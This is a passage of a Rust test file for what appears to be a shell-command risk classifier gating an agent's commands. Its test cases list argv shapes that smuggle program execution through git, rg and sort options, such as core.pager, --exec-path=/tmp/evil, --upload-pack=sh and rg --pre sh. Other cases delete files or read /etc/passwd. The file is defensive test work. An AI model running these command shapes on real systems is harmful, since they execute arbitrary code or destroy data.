        (
            "find",
            &[".", "-okdir", "rm", "{}", ";"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["-c", "core.pager=helper", "status"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--no-pager", "-c", "diff.external=helper", "diff"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["-c", "diff.external=helper", "log"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
    ];

    for (program, args, expected_kind, expected_rule_id) in cases {
        let args: Vec<String> = args.iter().map(|s| (*s).to_owned()).collect();
        let (level, findings) = classify_program(program, &args);
        assert_eq!(level, RiskLevel::Confirm, "{program} {args:?}");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == *expected_kind && f.rule_id == *expected_rule_id),
            "{program} {args:?}: expected ({expected_kind:?}, {expected_rule_id}), got {findings:?}"
        );
    }

    for (program, args) in [
        ("tree", vec!["src"]),
        ("tree", vec!["-o", "out.txt", "src"]),
        ("find", vec!["."]),
        ("rg", vec!["pattern", "src"]),
        ("sort", vec!["input"]),
        ("git", vec!["status"]),
        ("git", vec!["rev-parse", "HEAD"]),
        ("git", vec!["worktree", "list"]),
        ("git", vec!["branch", "-a"]),
        ("git", vec!["diff", "-c"]),
        ("rg", vec!["-c", "pattern"]),
        ("sort", vec!["-c", "file"]),
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let (level, findings) = classify_program(program, &args);
        assert_eq!(level, RiskLevel::Safe, "{program} {args:?}");
        assert!(
            findings.iter().any(|f| f.rule_id == "shell.risk.read_only"),
            "{program} {args:?}"
        );
    }

    assert_eq!(
        classify_program(
            "git",
            &["branch".into(), "-c".into(), "old".into(), "new".into()]
        )
        .0,
        RiskLevel::Confirm
    );
    assert_eq!(
        classify_program("git", &["commit".into(), "-c".into(), "HEAD".into()]).0,
        RiskLevel::Low
    );
}

#[test]
fn payload_flag_risk_matrix_covers_git_and_read_only_shapes() {
    let cases: &[(&str, &[&str], RiskKind, &str)] = &[
        (
            "git",
            &["-c", "core.pager=helper", "status"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--config-env=core.pager=ENV", "log"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--config-env", "core.pager=ENV", "log"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--exec-path=/tmp/evil", "foo"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--exec-path", "/tmp/evil", "foo"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--attr-source=HEAD", "status"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--attr-source", "HEAD", "status"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["-p", "log"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["--paginate", "log"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["ls-remote", "--upload-pack=sh", "origin"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["push", "--receive-pack=helper", "origin"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["diff", "--output=/tmp/x"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["diff", "--output", "/tmp/x"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["log", "--ext-diff"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["show", "--textconv"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["diff", "--no-index", "a", "b"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "git",
            &["branch", "-D", "main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "-c", "old", "new"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "-f", "main", "HEAD"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "-u", "origin/main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "-uorigin/main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "-df", "main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--force", "main", "HEAD"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--set-upstream-to=origin/main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--unset-upstream"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--edit-description"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--delete-merged", "origin/*"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--forc", "main", "HEAD"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--edit-desc"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--unset-up"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--set-upstream-t=origin/main"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--mov", "a", "b"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--cop", "a", "b"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--delete-m", "origin/*"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--co", "a", "b"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["branch", "--del", "origin/*"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["worktree", "add", "../w"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["worktree", "remove", "--force", "../w"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["worktree", "move", "a", "b"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "git",
            &["worktree", "prune"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "rg",
            &["--pre", "sh", "p", "."],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "rg",
            &["--hostname-bin", "sh", "p"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "rg",
            &["--search-zip", "p"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "rg",
            &["-z", "p"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "sort",
            &["--compress-program", "sh", "f"],
            RiskKind::ExecVehicle,
            "shell.risk.exec_vehicle",
        ),
        (
            "find",
            &[".", "-fls", "out"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "find",
            &[".", "-fprint", "out"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "find",
            &[".", "-fprint0", "out"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "find",
            &[".", "-fprintf", "out", "%p"],
            RiskKind::Destructive,
            "shell.risk.destructive",
        ),
        (
            "sed",
            &["-i", "s/a/b/", "f"],
            RiskKind::Destructive,
            "shell.risk.in_place_edit",
        ),
        (
            "sed",
            &["--in-place", "s/a/b/", "f"],
            RiskKind::Destructive,
            "shell.risk.in_place_edit",
        ),
    ];

    for (program, args, kind, rule_id) in cases {
        let args: Vec<String> = args.iter().map(|s| (*s).to_owned()).collect();
        let risk = payload_flag_risk(program, &args);
        assert_eq!(
            risk.map(|(kind, rule_id, _)| (kind, rule_id)),
            Some((*kind, *rule_id)),
            "{program} {args:?}"
        );
        assert!(
            risk.is_some_and(|(_, _, reason)| !reason.is_empty()),
            "{program} {args:?}: empty reason"
        );
        let (level, findings) = classify_program(program, &args);
        assert_eq!(level, RiskLevel::Confirm, "{program} {args:?}");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == *kind && f.rule_id == *rule_id),
            "{program} {args:?}: expected ({kind:?}, {rule_id}), got {findings:?}"
        );
    }
}

#[test]
fn package_script_subcommands_keep_their_classification() {
    for (program, args) in [
        ("npm", vec!["test"]),
        ("pnpm", vec!["start"]),
        ("yarn", vec!["exec", "foo"]),
        ("npm", vec!["run", "build"]),
        ("cargo", vec!["run", "--bin", "x"]),
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let (level, findings) = classify_program(program, &args);
        assert_eq!(level, RiskLevel::Confirm, "{program} {args:?}");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == RiskKind::Package && f.rule_id == "shell.risk.package"),
            "{program} {args:?}: {findings:?}"
        );
    }
    let args: Vec<String> = ["run", "python", "script.py"]
        .into_iter()
        .map(str::to_owned)
        .collect();
    let (level, findings) = classify_program("uv", &args);
    assert_eq!(level, RiskLevel::Confirm);
    assert!(
        findings.iter().any(|f| f.kind == RiskKind::Interpreter),
        "uv run python script.py: {findings:?}"
    );
    let args: Vec<String> = ["test"].into_iter().map(str::to_owned).collect();
    let (level, findings) = classify_program("bun", &args);
    assert_eq!(level, RiskLevel::Confirm);
    assert!(
        findings.iter().any(|f| f.kind == RiskKind::Interpreter),
        "bun test: {findings:?}"
    );
}

#[test]
fn local_runner_forms_use_interpreter_findings() {
    assert_eq!(class_of("pytest"), CommandClass::Interpreter);
    assert_eq!(class_of("uv"), CommandClass::Package);
    assert_eq!(class_of("bun"), CommandClass::Package);
    assert_eq!(class_of("deno"), CommandClass::Package);

    let abs_entry = if cfg!(windows) {
        "C:\\abs\\run.ts"
    } else {
        "/abs/run.ts"
    };
    for argv in [
        &["pytest", "tests/test_a.py"][..],
        &["uv", "run", "python", "script.py"][..],
        &["uv", "run", "pytest"][..],
        &["bun", "run", "./scripts/run.ts"][..],
        &["bun", "run", "../shared/run.ts"][..],
        &["bun", "run", abs_entry][..],
        &["bun", "test"][..],
        &["deno", "run", "scripts/run.ts"][..],
        &["deno", "test"][..],
        &["deno", "eval", "console.log(1)"][..],
        &["python3", "script.py"][..],
        &["node", "script.js"][..],
        &["bash", "script.sh"][..],
    ] {
        assert_interpreter(argv);
    }
}

#[test]
fn uv_environment_changes_and_remote_forms_stay_package() {
    for argv in [
        &["uv", "pip", "install", "requests"][..],
        &["uv", "pip", "uninstall", "requests"][..],
        &["uv", "sync"][..],
        &["uv", "tool", "install", "ruff"][..],
        &["uv", "tool", "run", "ruff"][..],
        &["uv", "add", "requests"][..],
        &["uv", "run", "--with", "requests", "python", "script.py"][..],
        &["uv", "run", "--with=requests", "python", "script.py"][..],
        &[
            "uv",
            "run",
            "--with-requirements",
            "reqs.txt",
            "python",
            "script.py",
        ][..],
        &[
            "uv",
            "run",
            "--with-requirements=reqs.txt",
            "python",
            "script.py",
        ][..],
        &["uv", "run", "--with-editable", ".", "python", "script.py"][..],
        &["uv", "run", "--with-editable=.", "python", "script.py"][..],
        &["uv", "run", "--from", "pkg", "tool"][..],
        &["uv", "run", "--from=pkg", "tool"][..],
        &["uv", "run", "--python", "3.12", "python", "script.py"][..],
        &["uv", "run", "--python=3.12", "python", "script.py"][..],
        &["uv", "run", "-w", "pkg", "python", "script.py"][..],
        &["uv", "run", "-wpkg", "python", "script.py"][..],
        &[
            "uv",
            "run",
            "env",
            "UV_INDEX_URL=https://example.test",
            "python",
            "script.py",
        ][..],
        &[
            "uv",
            "run",
            "--",
            "env",
            "UV_INDEX_URL=https://example.test",
            "python",
            "script.py",
        ][..],
        &["uv", "run", "sudo", "python", "script.py"][..],
        &["uv", "run", "rtk", "python", "script.py"][..],
        &["uv", "run", "uv", "pip", "install", "requests"][..],
    ] {
        assert_not_interpreter(argv, RiskKind::Package);
    }
    assert_not_interpreter(&["uvx", "ruff"], RiskKind::Unknown);
}

#[test]
fn bun_and_deno_package_remote_forms_are_not_interpreter() {
    for argv in [
        &["bun", "install"][..],
        &["bun", "add", "zod"][..],
        &["bun", "update"][..],
        &["bun", "x", "cowsay"][..],
        &["bun", "run", "https://example.test/a.ts"][..],
        &["bun", "run", "--", "https://example.test/a.ts"][..],
        &["bun", "run", "http://example.test/a.ts"][..],
        &["bun", "run", "npm:cowsay"][..],
        &["bun", "run", "@scope/pkg"][..],
        &["bun", "run", "--", "@scope/pkg"][..],
        &["bun", "run", "pkg/subpath"][..],
        &["bun", "run", "nested/path/script.ts"][..],
        &["bun", "run", "fs"][..],
        &["bun", "run", "undici"][..],
        &["bun", "run", "test"][..],
        &["bun", "run", "script.ts"][..],
        &["bun", "test", "https://example.test/a.test.ts"][..],
        &["bun", "test", "--", "https://example.test/a.test.ts"][..],
        &["bun", "test", "npm:pkg"][..],
        &["deno", "install", "-g", "jsr:@scope/tool"][..],
        &["deno", "upgrade"][..],
        &["deno", "run", "npm:cowsay"][..],
        &["deno", "run", "npm:@scope/pkg"][..],
        &["deno", "run", "jsr:@std/path"][..],
        &["deno", "run", "jsr:@scope/pkg"][..],
        &["deno", "run", "https://example.test/run.ts"][..],
        &["deno", "run", "--", "https://example.test/run.ts"][..],
        &["deno", "run", "http://example.test/run.ts"][..],
        &["deno", "test", "https://example.test/t.ts"][..],
        &["deno", "test", "--", "https://example.test/t.ts"][..],
        &["bun", "test", "jsr:@scope/pkg"][..],
        &["deno", "eval", "npm:pkg"][..],
        &["deno", "run", "--allow-read", "scripts/run.ts"][..],
        &["deno", "run", "--allow-write", "scripts/run.ts"][..],
        &["deno", "run", "--allow-net", "scripts/run.ts"][..],
        &["deno", "run", "--deny-write", "scripts/run.ts"][..],
        &["deno", "run", "--unstable", "scripts/run.ts"][..],
        &["deno", "run", "--unstable-kv", "scripts/run.ts"][..],
        &["deno", "run", "--no-remote", "scripts/run.ts"][..],
        &["deno", "run", "--no-check", "scripts/run.ts"][..],
    ] {
        assert_not_interpreter(argv, RiskKind::Package);
    }
    assert_not_interpreter(&["bunx", "cowsay"], RiskKind::Unknown);
}

#[test]
fn runner_option_boundary_does_not_treat_payload_as_installation_options() {
    for argv in [
        &["uv", "run", "python", "script.py", "--with", "x"][..],
        &["uv", "run", "python", "script.py", "--with=requests"][..],
        &["uv", "run", "python", "script.py", "-wpkg"][..],
        &[
            "uv",
            "run",
            "python",
            "script.py",
            "--with-requirements",
            "reqs.txt",
        ][..],
        &["uv", "run", "python", "script.py", "--with-editable", "."][..],
        &["uv", "run", "python", "script.py", "--from", "pkg"][..],
        &["uv", "run", "python", "script.py", "--python", "3.12"][..],
        &["uv", "run", "--", "python", "script.py", "--with", "x"][..],
        &["uv", "run", "--", "python", "script.py", "--with=requests"][..],
        &["uv", "run", "--", "python", "script.py", "-wpkg"][..],
        &["bun", "run", "./scripts/run.ts", "https://example.test/api"][..],
        &[
            "bun",
            "run",
            "--",
            "./scripts/run.ts",
            "https://example.test/api",
        ][..],
        &[
            "bun",
            "test",
            "tests/a.test.ts",
            "--",
            "https://example.test",
        ][..],
        &["deno", "run", "scripts/run.ts", "https://example.test/api"][..],
        &[
            "deno",
            "run",
            "--quiet",
            "scripts/run.ts",
            "https://example.test/api",
        ][..],
        &[
            "deno",
            "run",
            "--no-prompt",
            "--cached-only",
            "scripts/run.ts",
        ][..],
        &[
            "deno",
            "run",
            "--",
            "scripts/run.ts",
            "https://example.test/api",
        ][..],
        &[
            "deno",
            "test",
            "scripts/a_test.ts",
            "--",
            "https://example.test",
        ][..],
    ] {
        assert_interpreter(argv);
    }
    for program in ["pytest", "uv", "bun", "deno"] {
        let (level, _) = classify_program(program, &["--version".into()]);
        assert_eq!(level, RiskLevel::Safe, "{program} --version");
    }
    for argv in [
        &["uv"][..],
        &["uv", "run"][..],
        &["uv", "run", "--"][..],
        &["uv", "run", "--unknown-flag", "python", "script.py"][..],
        &["bun"][..],
        &["bun", "run"][..],
        &["bun", "run", "--unknown-flag", "script.ts"][..],
        &["deno"][..],
        &["deno", "run"][..],
        &["deno", "eval"][..],
        &["deno", "run", "--unknown-flag", "scripts/run.ts"][..],
    ] {
        assert_not_interpreter(argv, RiskKind::Package);
    }
}

#[test]
fn bun_run_requires_explicit_local_path_syntax() {
    let dir = tempfile::tempdir().expect("tempdir");
    std::fs::write(dir.path().join("script.ts"), b"console.log(1)").expect("write script.ts");
    std::fs::write(
        dir.path().join("package.json"),
        br#"{"scripts":{"test":"bun test"}}"#,
    )
    .expect("write package.json");

    let check = |argv: &[&str], expect_interpreter: bool| {
        let args: Vec<String> = argv[1..].iter().map(|s| (*s).to_owned()).collect();
        let (level, findings) = classify_program_at(argv[0], &args, Some(dir.path()));
        assert_eq!(level, RiskLevel::Confirm, "{argv:?}: {findings:?}");
        let has_interp = findings
            .iter()
            .any(|f| f.rule_id == "shell.risk.interpreter" && f.kind == RiskKind::Interpreter);
        assert_eq!(has_interp, expect_interpreter, "{argv:?}: {findings:?}");
    };

    let abs_entry = if cfg!(windows) {
        "C:\\abs\\run.ts"
    } else {
        "/abs/run.ts"
    };
    // Explicit local path syntax is classified as Interpreter purely from argv syntax.
    check(&["bun", "run", "./script.ts"], true);
    check(&["bun", "run", "./scripts/run.ts"], true);
    check(&["bun", "run", "../shared/run.ts"], true);
    check(&["bun", "run", abs_entry], true);
    // Bare files, manifest script names, scoped packages, and unknown slash names stay Package
    // even when a matching file or package.json script exists in cwd (no host fs reads).
    check(&["bun", "run", "script.ts"], false);
    check(&["bun", "run", "test"], false);
    check(&["bun", "run", "fs"], false);
    check(&["bun", "run", "undici"], false);
    check(&["bun", "run", "@scope/pkg"], false);
    check(&["bun", "run", "pkg/subpath"], false);
    check(&["bun", "run", "missing.ts"], false);
    check(&["bun", "run", "missing-script"], false);
}

#[test]
fn git_branch_listing_shapes_stay_safe() {
    for args in [
        vec!["branch", "-a"],
        vec!["branch", "--list"],
        vec!["branch", "--all"],
        vec!["branch", "--verbose"],
        vec!["branch", "--format=%(refname)"],
        vec!["branch", "--color=always"],
        vec!["branch", "--no-color"],
        vec!["branch", "--show-current"],
        vec!["branch", "--contains", "HEAD"],
        vec!["branch", "--merged"],
        vec!["branch", "--track", "origin/main"],
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let (level, findings) = classify_program("git", &args);
        assert_eq!(level, RiskLevel::Safe, "git {args:?}");
        assert!(
            findings.iter().any(|f| f.rule_id == "shell.risk.read_only"),
            "git {args:?}: {findings:?}"
        );
        assert!(payload_flag_risk("git", &args).is_none(), "git {args:?}");
    }
}

#[test]
fn git_symbolic_ref_read_only_shape_matrix() {
    // Spec 341 C5: the read-only shape is one positional operand and exact
    // read-only flags; every other shape is a mutation (step 4 unresolvable),
    // so a stored `["git","symbolic-ref"]` prefix no longer unlocks writes.
    for args in [
        vec!["symbolic-ref", "HEAD"],
        vec!["symbolic-ref", "-q", "--short", "HEAD"],
        vec!["symbolic-ref", "--no-recurse", "HEAD"],
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let (level, findings) = classify_program("git", &args);
        assert_eq!(level, RiskLevel::Safe, "git {args:?}");
        assert!(
            findings.iter().any(|f| f.rule_id == "shell.risk.read_only"),
            "git {args:?}: {findings:?}"
        );
    }
    for args in [
        vec!["symbolic-ref", "HEAD", "refs/heads/x"],
        vec!["symbolic-ref", "-m", "why", "HEAD", "refs/heads/y"],
        vec!["symbolic-ref", "--delete", "HEAD"],
        vec!["symbolic-ref", "-d", "HEAD"],
        vec!["symbolic-ref", "--del", "HEAD"],
        vec!["symbolic-ref", "--bogus", "HEAD"],
        vec!["symbolic-ref"],
        vec!["symbolic-ref", "--sho", "HEAD"],
        vec!["symbolic-ref", "--", "HEAD"],
        vec!["symbolic-ref", "-qm", "HEAD"],
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let (level, findings) = classify_program("git", &args);
        assert_eq!(level, RiskLevel::Confirm, "git {args:?}");
        assert!(
            findings
                .iter()
                .any(|f| f.kind == RiskKind::Destructive && f.rule_id == "shell.risk.destructive"),
            "git {args:?}: {findings:?}"
        );
    }
}

#[test]
fn tree_output_is_not_a_program_level_finding() {
    let args: Vec<String> = ["-o", "out.txt", "src"]
        .into_iter()
        .map(str::to_owned)
        .collect();
    let (level, findings) = classify_program("tree", &args);
    assert_eq!(level, RiskLevel::Safe, "tree {args:?}");
    assert!(
        findings.iter().any(|f| f.rule_id == "shell.risk.read_only"),
        "tree {args:?}: {findings:?}"
    );
    assert!(payload_flag_risk("tree", &args).is_none());
}

#[test]
fn tree_output_paths_are_writes() {
    for args in [
        vec!["-o", "out.txt", "src"],
        vec!["-oout.txt", "src"],
        vec!["--output", "out.txt", "src"],
        vec!["--output=out.txt", "src"],
    ] {
        let args: Vec<String> = args.into_iter().map(str::to_owned).collect();
        let paths = path_args("tree", &args);
        assert!(
            paths.contains(&PathArg {
                value: "out.txt".into(),
                access: Access::Write,
                escalated: false,
            }),
            "{args:?}: {paths:?}"
        );
        assert!(
            paths.contains(&PathArg {
                value: "src".into(),
                access: Access::Read,
                escalated: false,
            }),
            "{args:?}: {paths:?}"
        );
    }
}

#[test]
fn hf_download_write_directories_are_classified() {
    assert_eq!(
        path_args(
            "hf",
            &[
                "download".into(),
                "llama/x".into(),
                "--local-dir".into(),
                "models".into(),
            ],
        ),
        vec![PathArg {
            value: "models".into(),
            access: Access::Write,
            escalated: false,
        }]
    );
    assert_eq!(
        path_args(
            "hf",
            &[
                "download".into(),
                "x".into(),
                "--local-dir=models".into(),
                "--cache-dir".into(),
                "cache".into(),
            ],
        ),
        vec![
            PathArg {
                value: "models".into(),
                access: Access::Write,
                escalated: false,
            },
            PathArg {
                value: "cache".into(),
                access: Access::Write,
                escalated: false,
            },
        ]
    );
    assert!(path_args("hf", &["download".into(), "x".into()]).is_empty());
    assert!(
        path_args(
            "hf",
            &[
                "models".into(),
                "ls".into(),
                "--local-dir".into(),
                "models".into(),
            ],
        )
        .is_empty()
    );
    assert!(
        path_args(
            "definitely-unknown",
            &["--local-dir".into(), "models".into()],
        )
        .is_empty()
    );
    assert!(
        path_args(
            "gh",
            &[
                "pr".into(),
                "list".into(),
                "--local-dir".into(),
                "models".into(),
            ],
        )
        .is_empty()
    );
}

fn path_args_of(program: &str, argv: &[&str]) -> Vec<PathArg> {
    let args: Vec<String> = argv.iter().map(|arg| (*arg).to_owned()).collect();
    path_args(program, &args)
}

fn read_path(value: &str) -> PathArg {
    PathArg {
        value: value.to_owned(),
        access: Access::Read,
        escalated: false,
    }
}

fn write_path(value: &str) -> PathArg {
    PathArg {
        value: value.to_owned(),
        access: Access::Write,
        escalated: false,
    }
}

#[test]
fn git_global_retarget_arguments_become_path_targets() {
    let cases: &[(&[&str], Vec<PathArg>)] = &[
        (&["-C", "/other", "status"], vec![read_path("/other")]),
        (
            &["-C", "a", "-C", "b", "status"],
            vec![read_path("a"), read_path("a/b")],
        ),
        (
            &["-C", "/first", "-C", "second", "diff"],
            vec![read_path("/first"), read_path("/first/second")],
        ),
        (
            &["-C", "a", "-C", "/abs", "status"],
            vec![read_path("a"), read_path("/abs")],
        ),
        (
            &["--git-dir=/other/.git", "status"],
            vec![write_path("/other/.git")],
        ),
        (
            &["--git-dir", "/other/.git", "status"],
            vec![write_path("/other/.git")],
        ),
        (&["--work-tree=/other", "diff"], vec![read_path("/other")]),
        (
            &["--work-tree", "/other", "checkout", "."],
            vec![write_path("/other")],
        ),
        (
            &["-C", "a", "--git-dir=.git", "status"],
            vec![read_path("a"), write_path("a/.git")],
        ),
        (
            &["--git-dir=../a/.git", "-C", "a", "status"],
            vec![read_path("a"), write_path("a/../a/.git")],
        ),
        (
            &["-C", "a", "--work-tree=sub", "status"],
            vec![read_path("a"), read_path("a/sub")],
        ),
        (
            &["-C", "a", "add", "f"],
            vec![write_path("a"), write_path("a/f")],
        ),
        (&["add", "."], vec![write_path(".")]),
        (&["-C", "/other", "frobnicate"], vec![write_path("/other")]),
        (&["-C", "status"], vec![write_path("status")]),
        (&["--work-tree", "/other"], vec![write_path("/other")]),
        (&["-C", "-c", "status"], vec![write_path("-c")]),
        (&["-C"], Vec::new()),
        (&["--git-dir"], Vec::new()),
        (&["--work-tree"], Vec::new()),
    ];
    for (argv, expected) in cases {
        assert_eq!(path_args_of("git", argv), *expected, "{argv:?}");
    }
}

#[test]
fn git_retarget_access_follows_read_only_and_payload_flags() {
    for argv in [
        &["-C", "/other", "status"][..],
        &["-C", "/other", "diff"][..],
        &["-C", "/other", "log"][..],
        &["-C", "/other", "show"][..],
        &["-C", "/other", "rev-parse"][..],
        &["-C", "/other", "branch"][..],
        &["-C", "/other", "worktree", "list"][..],
        &["-C", "/other", "remote", "-v"][..],
        &["-C", "/other", "config", "--get"][..],
        &["-C", "/other", "cat-file", "-t", "HEAD"][..],
        &["-C", "/other", "symbolic-ref", "HEAD"][..],
    ] {
        assert_eq!(
            path_args_of("git", argv),
            vec![read_path("/other")],
            "{argv:?}"
        );
    }
    for argv in [
        &["-C", "/other", "checkout", "."][..],
        &["-C", "/other", "commit", "-m", "x"][..],
        &["-C", "/other", "branch", "-D", "main"][..],
        &["-C", "/other", "worktree", "remove", "w"][..],
        &["-C", "/other", "remote", "add", "o", "u"][..],
        &["-C", "/other", "config", "--unset", "k"][..],
        &["-C", "/other", "symbolic-ref", "HEAD", "refs/heads/x"][..],
        &["-C", "/other", "frobnicate"][..],
        &["-C", "/other", "merge", "--ff-only", "origin/main"][..],
    ] {
        assert_eq!(
            path_args_of("git", argv),
            vec![write_path("/other")],
            "{argv:?}"
        );
    }
    for argv in [
        &["-c", "core.pager=cat", "-C", "/other", "status"][..],
        &["-C", "/other", "-c", "core.pager=cat", "status"][..],
        &["--no-pager", "-C", "/other", "diff", "--output=/tmp/x"][..],
        &["-c", "k=v", "--work-tree=/other", "diff"][..],
        &["--work-tree=/other", "-p", "log"][..],
    ] {
        assert_eq!(
            path_args_of("git", argv)[0],
            write_path("/other"),
            "{argv:?}"
        );
    }
    assert_eq!(
        path_args_of("git", &["-C", "/other", "add", "f"]),
        vec![write_path("/other"), write_path("/other/f")]
    );
    assert_eq!(
        path_args_of("git", &["-C", "/other", "diff", "--no-index", "a", "b"]),
        vec![
            write_path("/other"),
            read_path("/other/a"),
            read_path("/other/b"),
        ]
    );
}

#[test]
fn git_no_index_orderfile_and_pathspec_are_reads() {
    assert_eq!(
        path_args_of("git", &["diff", "--no-index", "/etc/passwd", "/dev/null"]),
        vec![read_path("/etc/passwd"), read_path("/dev/null")]
    );
    assert_eq!(
        path_args_of("git", &["-C", "a", "diff", "--no-index", "x", "y"]),
        vec![write_path("a"), read_path("a/x"), read_path("a/y")]
    );
    assert_eq!(
        path_args_of("git", &["diff", "--no-index", "--", "a", "b"]),
        vec![read_path("a"), read_path("b")]
    );
    assert_eq!(
        path_args_of(
            "git",
            &["diff", "--no-index", "--stat-width", "100", "p1", "p2"]
        ),
        vec![read_path("100"), read_path("p1"), read_path("p2")]
    );

    assert_eq!(
        path_args_of("git", &["diff", "-O", "/etc/passwd"]),
        vec![read_path("/etc/passwd")]
    );
    assert_eq!(
        path_args_of("git", &["log", "-Oorder.txt"]),
        vec![read_path("order.txt")]
    );
    assert_eq!(
        path_args_of("git", &["show", "-O", "order.txt"]),
        vec![read_path("order.txt")]
    );
    assert_eq!(
        path_args_of("git", &["-C", "a", "diff", "-O", "rel"]),
        vec![read_path("a"), read_path("a/rel")]
    );
    assert_eq!(
        path_args_of("git", &["-C", "a", "diff", "--output=out", "-O", "order"]),
        vec![write_path("a"), read_path("a/order")]
    );

    for argv in [
        &["status", "--", "src"][..],
        &["diff", "--", "src"][..],
        &["log", "--", "src"][..],
        &["show", "--", "src"][..],
    ] {
        assert_eq!(
            path_args_of("git", argv),
            vec![read_path("src")],
            "{argv:?}"
        );
    }
    assert_eq!(
        path_args_of("git", &["-C", "a", "status", "--", "src"]),
        vec![read_path("a"), read_path("a/src")]
    );
    assert_eq!(
        path_args_of("git", &["-C", "a", "status", "--", "a"]),
        vec![read_path("a"), read_path("a/a")]
    );

    assert_eq!(
        path_args_of("git", &["diff", "-O", "x", "--", "x"]),
        vec![read_path("x")]
    );
    assert_eq!(
        path_args_of("git", &["--git-dir=a", "--work-tree=a", "status"]),
        vec![write_path("a")]
    );
    assert_eq!(
        path_args_of("git", &["--work-tree=a", "--git-dir=a", "status"]),
        vec![write_path("a")]
    );
}

#[test]
fn git_forms_outside_the_table_produce_no_target() {
    for argv in [
        &["log", "HEAD~1..HEAD"][..],
        &["show", "HEAD:src/main.rs"][..],
        &["diff", "HEAD~1"][..],
        &["branch", "--", "pattern"][..],
        &["remote", "show", "--", "origin"][..],
        &["config", "--get", "--", "key"][..],
        &["worktree", "list", "--", "x"][..],
        &["rev-parse", "--", "x"][..],
        &["status", "-O", "x"][..],
        &["diff", "--orderfile=/etc/passwd"][..],
        &["diff", "--order-file", "/etc/passwd"][..],
        &["-C/other", "status"][..],
        &["-C=/other", "status"][..],
        &[
            "--namespace",
            "ns",
            "--super-prefix",
            "pfx/",
            "--exec-path",
            "/x",
            "--attr-source",
            "HEAD",
            "status",
        ][..],
